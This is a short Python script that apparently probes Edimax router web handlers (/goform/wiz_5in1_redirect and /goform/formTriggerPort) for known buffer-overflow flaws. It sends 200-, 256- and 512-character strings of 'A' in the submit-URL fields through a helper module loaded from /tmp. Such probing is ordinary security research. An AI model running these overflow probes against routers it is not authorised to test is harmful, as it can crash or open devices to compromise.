import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-redirect-shared-probe.json'
cases = []
for n in (200, 256, 512):
    cases.append({'name':f'wiz_5in1_redirect_submiturl_{n}','path':'/goform/wiz_5in1_redirect','body':f'rep_enable5g=1&rep_enable2g=1&submiturl={"A"*n}','markers':[]})
for n in (200, 256, 512):
    cases.append({'name':f'formTriggerPort_submiturl_{n}','path':'/goform/formTriggerPort','body':f'submit-url={"A"*n}','markers':[]})
p.CASES = cases
p.main()
